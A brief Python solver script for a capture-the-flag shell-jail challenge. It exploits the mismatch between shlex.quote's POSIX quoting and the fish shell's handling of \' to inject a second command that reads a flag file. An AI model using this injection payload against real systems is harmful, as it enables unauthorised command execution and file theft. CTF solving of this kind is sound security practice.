#!/usr/bin/env python3
# UOUO FISH JAIL solver (stdlib only). Sends one payload line, prints flag on stderr as RESULT:<flag>.
# Mechanism: shlex.quote() yields POSIX quoting, but fish treats \' as an escaped quote inside
# single quotes. Payload \'";cat /flag-*;#  makes fish close the quote state and run cat on the flag file.
import re
import sys

PAYLOAD = '\\\'";cat /flag-*;#'

sys.stdout.write(PAYLOAD + "\n")
sys.stdout.flush()

data = sys.stdin.read()
m = re.search(r"Alpaca\{[^\s}]*\}", data) or re.search(r"[A-Za-z0-9_]+\{[^\s}]*\}", data)
if m:
    sys.stderr.write("RESULT:" + m.group(0) + "\n")
else:
    sys.stderr.write("RESULT:NOT_FOUND\n")
    sys.stderr.write(data[-500:] + "\n")
